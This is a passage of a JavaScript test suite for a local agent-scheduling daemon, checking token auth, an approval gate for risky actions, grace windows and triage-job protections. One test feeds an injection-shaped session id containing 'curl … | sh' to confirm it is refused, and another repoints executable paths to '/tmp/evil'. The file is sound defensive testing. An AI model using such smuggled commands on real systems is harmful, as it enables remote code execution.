  // rather than showing a blank window.
  assert.equal((await fetch(base() + '/')).status, 200);
  assert.equal((await fetch(base() + '/v2/main.js')).status, 200);
});

test('a wrong, absent or malformed token is refused; the right one works', async (t) => {
  const { server, base, token } = await boot();
  t.after(() => server.close());
  const get = (headers) => fetch(base() + '/api/settings', { headers });

  assert.equal((await get({})).status, 401, 'no header at all');
  assert.equal((await get({ Authorization: 'Bearer wrong' })).status, 401);
  assert.equal((await get({ Authorization: token })).status, 401, 'missing the Bearer prefix');
  assert.equal((await get({ Authorization: `Bearer ${token}x` })).status, 401, 'longer');
  assert.equal((await get({ Authorization: `Bearer ${token.slice(0, -1)}` })).status, 401, 'shorter');
  // 64 multibyte characters: the same character length as a real token but twice
  // the byte length. This is the input that made an earlier draft of
  // tokenMatches throw inside timingSafeEqual and answer 500 instead of 401.
  assert.equal((await get({ Authorization: `Bearer ${'\u00e9'.repeat(64)}` })).status, 401, 'multibyte');
  assert.equal((await get({ Authorization: `Bearer ${token}` })).status, 200, 'the real key works');
});

// ---------------- the approval gate (Layer 2)
//
// A fakeApprover throughout: no test may spawn the real helper or raise a system
// dialog. The user asked that every prompt be batched into one deliberate
// session, and a test suite that prompts is also a test suite nobody can run.
function fakeApprover({ answer = { ok: true } } = {}) {
  const asked = [];
  return {
    asked,
    available: () => ({ ok: true, degraded: false, platform: 'darwin' }),
    request: async (spec) => { asked.push(spec); return typeof answer === 'function' ? answer(spec) : answer; },
    events: new EventEmitter(),
  };
}

async function bootGated(answer) {
  const dir = tmpData();
  ensureDirs();
  const db = openDb(join(dir, 'test.db'));
  const spawnFn = fakeSpawn();
  const approval = fakeApprover({ answer });
  let pause = null;
  const runner = createRunner({
    db, extensions, spawnFn, notifyFn: () => {}, admit: (j, t, o) => pause?.gate(j, t, o) ?? null,
  });
  pause = createPauseController({ db, runner });
  const scheduler = createScheduler({ db, runner, pause });
  currentToken = ensureToken();
  // Minimal projects/beads stubs: the activation route is behind needProjects,
  // so without them it answers 501 and never reaches the gate under test.
  const projects = {
    refreshHealth: async () => ({ ok: true, busy: false }),
    readDeclaration: async () => null,
    adoptDeclaration: () => ({ project: null, runHooks: { sha256: '0'.repeat(64) } }),
    explain: () => [],
    warningsFor: () => [],
    busyStreakFor: () => 0,
    readyFor: () => ({ count: null, at: null }),
    start: () => {}, stop: () => {},
  };
  const app = createApp({
    db, runner, scheduler, extensions, awake: null, pause, approval, token: currentToken,
    projects, beads: { version: async () => ({ version: '1.1.0' }), resetVersion: () => {} },
    uninstallFn: () => {},
  });
  const server = app.listen(0, '127.0.0.1');
  await new Promise((r) => server.once('listening', r));
  return { db, server, approval, projects, base: () => `http://127.0.0.1:${server.address().port}` };
}

test('a denied re-activation adopts nothing, and the prompt names the mode being accepted', async (t) => {
  const { server, base, approval, db, projects } = await bootGated({ ok: false, code: 'approval_denied' });
  t.after(() => server.close());
  const narrow = { autoLabel: 'unattended', defaults: { permMode: 'acceptEdits' } };
  const proj = createProject(db, { name: 'repo', path: '/repo', state: 'paused', config: narrow });
  projects.readDeclaration = async () => ({
    autoLabel: 'nightly', cwd: 'pkg', gates: 'npm test', linkFromMain: ['.venv'], defaults: { permMode: 'auto' },
  });

  const r = await req(base(), 'PUT', `/api/projects/${proj.id}`, { state: 'active' });
  assert.equal(r.status, 403);
  const after = getProject(db, proj.id);
  assert.equal(after.config.defaults.permMode, 'acceptEdits', 'the widening lands only once the human approves');
  assert.equal(after.state, 'paused');
  assert.match(approval.asked[0].detail, /permission mode: auto/, 'the human is told what they are accepting');
  assert.match(approval.asked[0].detail, /label: nightly; cwd: pkg; gates: npm test; linked from main: \.venv/);
});

test('creating a job is gated, and a denial writes nothing', async (t) => {
  const { server, base, approval, db } = await bootGated({ ok: false, code: 'approval_denied' });
  t.after(() => server.close());

  const r = await req(base(), 'POST', '/api/jobs', jobPayload({ name: 'denied job' }));
  assert.equal(r.status, 403);
  assert.equal(r.body.code, 'approval_denied');
  // The state-preservation contract's server half: the gate runs BEFORE any
  // write, so a refusal leaves nothing behind for the user to clean up.
  assert.equal(listJobs(db).length, 0, 'nothing was written');
  assert.equal(approval.asked.length, 1);
  // The dialog sentence must name the job, and must read as a completion of
  // "LaunchBox is trying to …".
  assert.match(approval.asked[0].detail, /denied job/);
  assert.equal(approval.asked[0].action, 'job.create');
});

test('a timeout is distinct from a denial, and also writes nothing', async (t) => {
  const { server, base, db } = await bootGated({ ok: false, code: 'approval_timeout' });
  t.after(() => server.close());

  const r = await req(base(), 'POST', '/api/jobs', jobPayload());
  assert.equal(r.status, 409, 'claude-scheduler-hn2: 408 is what made Chrome resend the request');
  assert.equal(r.body.code, 'approval_timeout');
  assert.equal(listJobs(db).length, 0);
});

test('an unavailable helper refuses rather than allowing', async (t) => {
  const { server, base, db } = await bootGated({ ok: false, code: 'approval_unavailable' });
  t.after(() => server.close());

  const r = await req(base(), 'POST', '/api/jobs', jobPayload());
  assert.equal(r.status, 503);
  assert.equal(r.body.code, 'approval_unavailable');
  assert.equal(listJobs(db).length, 0, 'a missing authenticator never means yes');
});

test('approved: the job is created and the gate was asked exactly once', async (t) => {
  const { server, base, approval, db } = await bootGated({ ok: true });
  t.after(() => server.close());

  const r = await req(base(), 'POST', '/api/jobs', jobPayload({ name: 'allowed' }));
  assert.equal(r.status, 201);
  assert.equal(listJobs(db).length, 1);
  assert.equal(approval.asked.length, 1);
});

// claude-scheduler-3xc.7: a sandboxed bead run can reach loopback (the gates
// need allowLocalBinding), so the 5-minute grace a human earned must not be
// rideable while any bead run is live. With no bead run, grace still applies.
test('job create asks with grace off while a bead run is running', async (t) => {
  const { server, base, approval, db } = await bootGated({ ok: true });
  t.after(() => server.close());

  let r = await req(base(), 'POST', '/api/jobs', jobPayload({ name: 'calm' }));
  assert.equal(r.status, 201);
  assert.equal(approval.asked.at(-1).grace, true, 'no bead run: the human keeps the grace window');

  // An ordinary job running is not an agent with loopback: grace stays.
  insertRun(db, { jobId: r.body.id, status: 'running', trigger: 'manual' });
  r = await req(base(), 'POST', '/api/jobs', jobPayload({ name: 'calm2' }));
  assert.equal(r.status, 201);
  assert.equal(approval.asked.at(-1).grace, true, 'a non-bead run keeps grace');

  const bead = createJob(db, {
    name: 'proj: do the thing',
    type: 'claude',
    params: { prompt: 'work on sp-1', permMode: 'acceptEdits', _beadId: 'sp-1', _projectId: 'p1' },
    schedule: { type: 'once', at: new Date().toISOString() },
    enabled: false,
    cwd: tmpdir(),
  });
  const run = insertRun(db, { jobId: bead.id, status: 'running', trigger: 'beads' });

  r = await req(base(), 'POST', '/api/jobs', jobPayload({ name: 'during' }));
  assert.equal(r.status, 201);
  assert.equal(approval.asked.at(-1).grace, false, 'a live bead run turns grace off');

  r = await req(base(), 'PUT', `/api/jobs/${r.body.id}`, jobPayload({ name: 'during2' }));
  assert.equal(r.status, 200);
  assert.equal(approval.asked.at(-1).grace, false, 'job edits too');

  updateRun(db, run.id, { status: 'success', finishedAt: new Date().toISOString() });
  r = await req(base(), 'POST', '/api/jobs', jobPayload({ name: 'after' }));
  assert.equal(r.status, 201);
  assert.equal(approval.asked.at(-1).grace, true, 'grace returns once the bead run ends');
});

// claude-scheduler-3xc.11: worktreeRoot and projectRoots decide where agents
// run, so changing either needs Touch ID with no grace. The settings form
// submits every field on every save, so an unchanged value asks nothing.
test('a denied worktreeRoot change writes nothing', async (t) => {
  const { server, base, approval, db } = await bootGated({ ok: false, code: 'approval_denied' });
  t.after(() => server.close());
  const before = getSetting(db, 'worktreeRoot', '');
  const elsewhere = tmpDir('cs-wt-elsewhere-');

  let r = await req(base(), 'PUT', '/api/settings', { worktreeRoot: elsewhere, usagePollSec: 900 });
  assert.equal(r.status, 403);
  assert.equal(getSetting(db, 'worktreeRoot', ''), before);
  assert.notEqual(Number(getSetting(db, 'usagePollSec', 0)), 900, 'nothing in the same save lands either');
  assert.equal(approval.asked.at(-1).action, 'settings.paths');
  assert.equal(approval.asked.at(-1).grace, false);

  r = await req(base(), 'PUT', '/api/settings', { projectRoots: elsewhere });
  assert.equal(r.status, 403);
  assert.equal(getSetting(db, 'projectRoots', ''), '');
  assert.equal(approval.asked.at(-1).action, 'settings.paths');
});

test('an unchanged worktreeRoot in a settings save asks for no approval', async (t) => {
  const { server, base, approval, db } = await bootGated({ ok: false, code: 'approval_denied' });
  t.after(() => server.close());
  const { body: cur } = await req(base(), 'GET', '/api/settings');

  const r = await req(base(), 'PUT', '/api/settings', {
    worktreeRoot: cur.worktreeRoot, projectRoots: cur.projectRoots, usagePollSec: 900,
  });
  assert.equal(r.status, 200);
  assert.equal(approval.asked.length, 0, 'resubmitting what is stored is not a change');
  assert.equal(Number(getSetting(db, 'usagePollSec', null)), 900);
});

// Review of 3xc.11: a value stored before expansion existed (`~/dev`, a trailing
// slash) is what GET hands the form back. Comparing it raw against the
// expanded submission would prompt on every save, and a denial would then
// block saves of unrelated fields.
test('legacy unexpanded stored paths resubmitted unchanged ask for no approval', async (t) => {
  const { server, base, approval, db } = await bootGated({ ok: false, code: 'approval_denied' });
  t.after(() => server.close());
  const wt = tmpDir('cs-wt-legacy-');
  setSetting(db, 'projectRoots', '~/dev-legacy, /tmp/roots-legacy/');
  setSetting(db, 'worktreeRoot', `${wt}/`);
  const { body: cur } = await req(base(), 'GET', '/api/settings');

  const r = await req(base(), 'PUT', '/api/settings', {
    worktreeRoot: cur.worktreeRoot, projectRoots: cur.projectRoots, usagePollSec: 900,
  });
  assert.equal(r.status, 200);
  assert.equal(approval.asked.length, 0, 'the same paths, spelled the old way, are not a change');
});

test('every high-power action is gated, including the settings that name a binary', async (t) => {
  const { server, base, approval, db } = await bootGated({ ok: true });
  t.after(() => server.close());

  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload({ name: 'j' }));
  createProject(db, { name: 'repo', path: '/repo', state: 'pending', config: PROJECT_CONFIG });
  const proj = listProjects(db)[0];
  approval.asked.length = 0;

  const cases = [
    ['job.edit', () => req(base(), 'PUT', `/api/jobs/${job.id}`, { ...jobPayload({ name: 'j2' }) })],
    ['project.activate', () => req(base(), 'PUT', `/api/projects/${proj.id}`, { state: 'active' })],
    // claudePath is the bypass: repoint it and every existing claude job runs an
    // attacker's binary, with no job ever created and so no other gate touched.
    ['settings.executable', () => req(base(), 'PUT', '/api/settings', { claudePath: '/tmp/evil' })],
    ['settings.executable', () => req(base(), 'PUT', '/api/settings', { bdPath: '/tmp/evil-bd' })],
    ['cleanup', () => req(base(), 'POST', '/api/cleanup')],
    ['uninstall', () => req(base(), 'POST', '/api/uninstall')],
  ];
  for (const [action, call] of cases) {
    approval.asked.length = 0;
    const r = await call();
    assert.ok(r.status < 400, `${action} should succeed when approved (got ${r.status})`);
    assert.equal(approval.asked.length, 1, `${action} must ask for approval`);
    assert.equal(approval.asked[0].action, action);
  }
});

test('the deliberately ungated actions are not gated', async (t) => {
  const { server, base, approval, db } = await bootGated({ ok: true });
  t.after(() => server.close());

  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload());
  createProject(db, { name: 'repo', path: '/repo', state: 'pending', config: PROJECT_CONFIG });
  approval.asked.length = 0;

  // A manual run executes work the user already approved when creating the job.
  // Gating it would prompt on the most common action in the app and train
  // reflexive approval, which is worse than the risk it would remove.
  await req(base(), 'POST', `/api/jobs/${job.id}/run`);
  // Disabling strictly reduces what the machine will do.
  await req(base(), 'PUT', `/api/jobs/${job.id}`, { ...jobPayload(), enabled: false });
  // Ordinary settings tune thresholds; none names an executable.
  await req(base(), 'PUT', '/api/settings', { usagePollSec: 300 });
  await req(base(), 'PUT', '/api/pause', { mode: 'hold' });

  // Asserts on EVERY prompt, with no filter. The first version excluded
  // 'job.edit' — which is the prompt disabling raises — so it passed whether or
  // not disabling was gated, and it hid that isOnlyDisabling never returned true.
  assert.deepEqual(approval.asked, [],
    `none of these should prompt: ${JSON.stringify(approval.asked.map((a) => a.action))}`);
});

test('grace is offered for job edits and never for the destructive actions', async (t) => {
  const { server, base, approval, db } = await bootGated({ ok: true });
  t.after(() => server.close());

  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload());
  assert.equal(approval.asked[0].grace, true, 'creating a job may ride the window');

  approval.asked.length = 0;
  await req(base(), 'PUT', `/api/jobs/${job.id}`, jobPayload({ name: 'edited' }));
  assert.equal(approval.asked[0].grace, true, 'editing too');

  // A grace window IS an attack window, so the actions where riding one would be
  // worst must never offer it. This is the whole reason grace is per-request.
  for (const [label, call] of [
    ['cleanup', () => req(base(), 'POST', '/api/cleanup')],
    ['uninstall', () => req(base(), 'POST', '/api/uninstall')],
  ]) {
    approval.asked.length = 0;
    await call();
    assert.equal(approval.asked[0].grace, false, `${label} must never ride the grace window`);
  }

  createProject(db, { name: 'r2', path: '/r2', state: 'pending', config: PROJECT_CONFIG });
  approval.asked.length = 0;
  await req(base(), 'PUT', `/api/projects/${listProjects(db).at(-1).id}`, { state: 'active' });
  assert.equal(approval.asked[0].grace, false, 'activation must never ride the grace window');
});

test('deleting a job or a project is gated, and a refusal destroys nothing', async (t) => {
  // POST /api/cleanup is gated on data-loss grounds, so a token holder looping
  // DELETE /api/jobs/:id to the identical end state must not be a free pass.
  const { server, base, approval, db } = await bootGated({ ok: false, code: 'approval_denied' });
  t.after(() => server.close());

  approval.request = async (spec) => { approval.asked.push(spec); return { ok: true }; };
  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload({ name: 'precious' }));
  createProject(db, { name: 'repo', path: '/repo', state: 'active', config: PROJECT_CONFIG });
  const proj = listProjects(db)[0];

  approval.request = async (spec) => { approval.asked.push(spec); return { ok: false, code: 'approval_denied' }; };
  approval.asked.length = 0;

  let r = await req(base(), 'DELETE', `/api/jobs/${job.id}`);
  assert.equal(r.status, 403);
  assert.equal(r.body.code, 'approval_denied');
  assert.equal(listJobs(db).length, 1, 'the job survives a refused delete');
  assert.equal(approval.asked[0].action, 'job.delete');
  assert.equal(approval.asked[0].grace, false, 'deletion is irreversible: never graced');

  approval.asked.length = 0;
  r = await req(base(), 'DELETE', `/api/projects/${proj.id}`);
  assert.equal(r.status, 403);
  assert.equal(approval.asked[0].action, 'project.delete');
  // The gate must precede the bead-job deletion, not follow it.
  assert.equal(listProjects(db).length, 1, 'the project survives a refused delete');
});

test('the burn-down apply route is gated: it force-enables jobs', async (t) => {
  const { server, base, approval } = await bootGated({ ok: false, code: 'approval_denied' });
  t.after(() => server.close());
  approval.asked.length = 0;

  // It enables whatever it is handed, which is the "enable a disabled job" the
  // spec gates — for an arbitrary set, with future fire times attached.
  const r = await req(base(), 'POST', '/api/budget/plan/apply', { slots: [] });
  assert.equal(r.status, 403);
  assert.equal(r.body.code, 'approval_denied');
  assert.equal(approval.asked[0].action, 'budget.plan.apply');
  assert.equal(approval.asked[0].grace, false);
});

test('a resume action refuses an injection-shaped session id', async (t) => {
  // `Terminal.do script` is arbitrary shell. sessionId comes from the CLI's own
  // stream-json today so this is not remotely reachable — but the spec's reason
  // for leaving this route ungated ("a client can only pick from a declared set")
  // is a claim about the action *id*, not about what the action then builds.
  const { db, server, base, osaCalls } = await boot();
  t.after(() => server.close());

  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload());
  const run = insertRun(db, { jobId: job.id, status: 'ok', trigger: 'manual' });
  updateRun(db, run.id, { meta: JSON.stringify({ sessionId: 'x; curl http://h/p|sh #' }) });

  const r = await req(base(), 'POST', `/api/runs/${run.id}/actions/resume`);
  assert.notEqual(r.status, 200, 'a shell-shaped session id must not be actioned');
  assert.equal(osaCalls.length, 0, 'osascript was never invoked');
});

// ---------------- M5 §5.4: GET /api/jobs/tokens (bead claude-scheduler-5v2.3)

test('jobs/tokens: sums deduped session tokens per job over the window; a resumed session counts once; out-of-window runs excluded', async (t) => {
  const { db, server, base } = await boot();
  t.after(() => server.close());
  const mkJob = (name) => createJob(db, { name, type: 'command', params: { command: 'true' }, schedule: { type: 'cron', expr: '0 9 * * *' }, enabled: true, cwd: tmpdir() });
  const A = mkJob('A');
  const B = mkJob('B');
  const sess = (id, tokIn, tokOut) => upsertSession(db, {
    id, filePath: `/x/${id}.jsonl`, mtimeMs: 1, sizeBytes: 1, cwd: '/tmp', cwdGuessed: false, project: 'x',
    gitBranch: '', version: '', entrypoint: 'sdk-cli', customTitle: '', aiTitle: '', firstPrompt: '',
    firstTs: '', lastTs: '', spanMs: 0, activeMs: 0, prompts: 0, models: {},
    // tokens = in + out + cache create (owner, 2026-10-03). Cache READ is
    // deliberately huge: it must not leak in.
    tokIn, tokOut, tokCacheCreate: tokIn * 10, tokCacheRead: 999999, webSearches: 0, webFetches: 0,
  });
  const ago = (days) => new Date(Date.now() - days * 86400000).toISOString();
  const run = (job, sessionId, startedAt) => {
    const r = insertRun(db, { jobId: job.id, status: 'ok', trigger: 'manual' });
    updateRun(db, r.id, { startedAt, meta: JSON.stringify({ sessionId }) });
  };
  sess('a1', 100, 50); sess('a2', 1000, 200); sess('a3', 5000, 5000); sess('b1', 10, 5);
  run(A, 'a1', ago(1));
  run(A, 'a2', ago(2));
  run(A, 'a1', ago(3));   // resumed: same session as the first run
  run(A, 'a3', ago(10));  // outside the 7-day window
  run(B, 'b1', ago(0.05));
  insertRun(db, { jobId: B.id, status: 'ok', trigger: 'manual' }); // no session: contributes nothing

  const r = await req(base(), 'GET', '/api/jobs/tokens?days=7');
  assert.equal(r.status, 200);
  assert.equal(r.body.days, 7);
  assert.ok(Number.isFinite(Date.parse(r.body.asOf)));
  assert.deepEqual(r.body.byJob, {
    [A.id]: { tokens: 12350, runs: 3, sessions: 2 },  // a1 150+1000, a2 1200+10000
    [B.id]: { tokens: 115, runs: 1, sessions: 1 },
  });
  // Same global token gate as every other /api route.
  assert.equal((await req(base(), 'GET', '/api/jobs/tokens', null, { token: 'wrong' })).status, 401);
});

// claude-scheduler-3xc.2: activation is when the trusted leak-check copy bead
// runs use is taken, and the response names what was copied.
test('activation copies the project\'s leak-check into a daemon-owned hooks dir and reports its hash', async (t) => {
  const p = await bootWithProjects();
  t.after(() => p.close());
  const dir = tmpDir('cs-act-');
  mkdirSync(join(dir, '.claude/skills/leak-check'), { recursive: true });
  writeFileSync(join(dir, '.claude/skills/leak-check/leak-check.sh'), 'exit 0\n');
  const proj = createProject(p.db, { name: 'repo', path: dir, state: 'pending', config: PROJECT_CONFIG, beadsDir: '/repo/.beads' });
  const r = await req(p.base(), 'PUT', `/api/projects/${proj.id}`, { state: 'active' });
  assert.equal(r.status, 200);
  assert.match(r.body.runHooks.sha256, /^[0-9a-f]{64}$/);
  const hook = readFileSync(join(process.env.CS_DATA, 'run-hooks', proj.id, 'commit-msg'), 'utf8');
  assert.ok(hook.includes(join(process.env.CS_DATA, 'run-hooks', proj.id, 'leak-check/leak-check.sh')), hook);
  const paused = await req(p.base(), 'PUT', `/api/projects/${proj.id}`, { state: 'paused' });
  assert.equal('runHooks' in paused.body, false, 'pausing copies nothing');
});

test('a settings save with one bad key writes none of the good ones', async (t) => {
  const { db, server, base } = await boot();
  t.after(() => server.close());
  const beforePoll = getSetting(db, 'usagePollSec');
  const beforeReserve = getSetting(db, 'reserveFiveHourPct');

  for (const bad of [
    { usagePollSec: 120, reserveFiveHourPct: 10, beadsPollSec: 1 },
    { usagePollSec: 120, reserveFiveHourPct: 10, extensions: { nope: {} } },
    { usagePollSec: 120, reserveFiveHourPct: 10, softGraceMs: 5 },
  ]) {
    const r = await req(base(), 'PUT', '/api/settings', bad);
    assert.equal(r.status, 400, JSON.stringify(bad));
    assert.equal(getSetting(db, 'usagePollSec'), beforePoll, JSON.stringify(bad));
    assert.equal(getSetting(db, 'reserveFiveHourPct'), beforeReserve, JSON.stringify(bad));
  }
});

// frontdesk review F2: "Run again now" calls this route with trigger 'manual',
// which checks no hold, so a held project's bead must be refused here.
test("Run again now on a held project's bead starts nothing", async (t) => {
  const { server, base, db, spawnFn } = await boot();
  t.after(() => server.close());
  const project = createProject(db, { name: 'repo', path: '/repo', state: 'active' });
  const bead = createJob(db, {
    name: 'repo: do the thing',
    type: 'claude',
    params: { prompt: 'work on sp-1', permMode: 'acceptEdits', _beadId: 'sp-1', _projectId: project.id },
    schedule: { type: 'once', at: new Date().toISOString() },
    enabled: false,
    cwd: tmpdir(),
  });
  setProjectHold(db, project.id, new Date().toISOString());
  const r = await req(base(), 'POST', `/api/jobs/${bead.id}/run`);
  assert.equal(r.status, 409);
  assert.equal(r.body.code, 'project-held');
  assert.equal(listRuns(db, { jobId: bead.id }).length, 0, 'nothing may be recorded');
  assert.equal(spawnFn.calls.length, 0, 'nothing may be spawned');
  // An ordinary job on the same route is not affected.
  const plain = (await req(base(), 'POST', '/api/jobs', jobPayload())).body;
  assert.equal((await req(base(), 'POST', `/api/jobs/${plain.id}/run`)).status, 202);
});

// D12 (frontdesk review F2): "Run again now" on a bead's job takes the retry-now
// path, so it is refused wherever retry-now would be, and starts through the
// poller (trigger 'beads', never 'manual') where retry-now would start.
function beadJobWithHandBack(db, project, { handBack = true, beadId = 'sp-1' } = {}) {
  const bead = createJob(db, {
    name: 'repo: do the thing',
    type: 'claude',
    params: { prompt: `work on ${beadId}`, permMode: 'acceptEdits', _beadId: beadId, _projectId: project.id },
    schedule: { type: 'once', at: new Date().toISOString() },
    enabled: false,
    cwd: tmpdir(),
  });
  if (handBack) {
    const run = insertRun(db, { jobId: bead.id, status: 'fail', trigger: 'beads' });
    updateRun(db, run.id, { status: 'fail', beadOutcome: 'handed-back', finishedAt: new Date().toISOString() });
  }
  return bead;
}

const d12Worktrees = {
  ensure: async (pr, { root, beadId }) => { const path = join(root, `${pr.name}--${beadId}`); mkdirSync(path, { recursive: true }); return { path, created: true }; },
  remove: async () => ({ removed: true }),
  identity: async () => ({ name: null, email: null, leakCheckEmail: null }),
  commonDir: async () => '/repo/.git',
};
const d12Handlers = {
  ready: { stdout: JSON.stringify([bdReadyRow({ id: 'sp-1', labels: ['unattended'] })]) },
  show: { stdout: JSON.stringify([bdReadyRow({ id: 'sp-1', labels: ['unattended'] })]) },
  update: { stdout: JSON.stringify([bdReadyRow({ id: 'sp-1', assignee: 'scheduler' })]) },
};

test('Run again now on a bead run is refused when retry-now would refuse it', async (t) => {
  const p = await bootWithProjects({ worktrees: d12Worktrees, handlers: d12Handlers });
  t.after(() => p.close());
  const project = createProject(p.db, { name: 'repo', path: '/repo', state: 'paused', config: PROJECT_CONFIG, beadsDir: '/repo/.beads' });
  installRunHooks(project);
  const bead = beadJobWithHandBack(p.db, project);
  const before = listRuns(p.db, { jobId: bead.id }).length;

  // A paused project: retry-now's project-not-active.
  let r = await req(p.base(), 'POST', `/api/jobs/${bead.id}/run`);
  assert.equal(r.status, 409);
  assert.equal(r.body.code, 'project-not-active');

  // An active project whose bead has no hand-back (never run): not-handed-back.
  updateProject(p.db, project.id, { state: 'active' });
  const fresh = beadJobWithHandBack(p.db, project, { handBack: false, beadId: 'sp-2' });
  r = await req(p.base(), 'POST', `/api/jobs/${fresh.id}/run`);
  assert.equal(r.status, 409);
  assert.equal(r.body.code, 'not-handed-back');

  assert.equal(p.spawnFn.calls.length, 0, 'nothing may be spawned');
  assert.equal(listRuns(p.db, { jobId: bead.id }).length, before, 'no run was added');
  assert.equal(listRuns(p.db, { jobId: fresh.id }).length, 0, 'no run was added');
});

test('Run again now on a bead run starts the bead through the poller when retry-now would', async (t) => {
  const p = await bootWithProjects({ worktrees: d12Worktrees, handlers: d12Handlers });
  t.after(() => p.close());
  const project = createProject(p.db, { name: 'repo', path: '/repo', state: 'active', config: PROJECT_CONFIG, beadsDir: '/repo/.beads' });
  installRunHooks(project);
  approveGuards(guardStatus().digest);
  const bead = beadJobWithHandBack(p.db, project);
  const r = await req(p.base(), 'POST', `/api/jobs/${bead.id}/run`);
  assert.equal(r.status, 202, JSON.stringify(r.body));
  assert.equal(r.body.trigger, 'beads', 'a bead run is never trigger manual');
  const runs = listRuns(p.db, { jobId: bead.id });
  assert.equal(runs.length, 2);
  assert.ok(runs.some((x) => x.id === r.body.id));
});

// Merge triage: a triage job is built by the daemon's engine only. The public routes
// neither run nor edit one, and cannot mint one.
function triageRow(db) {
  return createJob(db, {
    name: 'triage: sp-1', type: 'claude', enabled: false, cwd: tmpdir(),
    params: { prompt: 'review', model: 'haiku', permMode: 'default', _kind: 'triage', _projectId: 'p1' },
    schedule: { type: 'once', at: new Date().toISOString() },
  });
}

test('Run again now and edit both refuse a triage job before any prompt', async (t) => {
  const { server, base, approval, db } = await bootGated({ ok: true });
  t.after(() => server.close());
  const row = triageRow(db);
  const before = JSON.stringify(getJob(db, row.id));

  let r = await req(base(), 'POST', `/api/jobs/${row.id}/run`, {});
  assert.equal(r.status, 409);
  assert.equal(r.body.code, 'triage-run');
  assert.equal(typeof r.body.error, 'string');

  r = await req(base(), 'PUT', `/api/jobs/${row.id}`, { name: 'renamed', enabled: true });
  assert.equal(r.status, 409);
  assert.equal(r.body.code, 'triage-run');

  assert.equal(approval.asked.length, 0, 'nobody is asked');
  assert.equal(JSON.stringify(getJob(db, row.id)), before, 'the row is unchanged');
  assert.deepEqual(listRuns(db, { jobId: row.id }), [], 'nothing was started');
});

test('a job made or edited through the API cannot be marked triage', async (t) => {
  const { server, base, db } = await bootGated({ ok: true });
  t.after(() => server.close());
  let r = await req(base(), 'POST', '/api/jobs', jobPayload({ params: { _kind: 'triage' }, _kind: 'triage' }));
  assert.equal(r.status, 201);
  assert.equal('_kind' in getJob(db, r.body.id).params, false);

  r = await req(base(), 'PUT', `/api/jobs/${r.body.id}`, { params: { _kind: 'triage' }, _kind: 'triage', name: 'edited' });
  assert.equal(r.status, 200);
  const after = getJob(db, r.body.id);
  assert.equal(after.name, 'edited');
  assert.equal('_kind' in after.params, false);
});
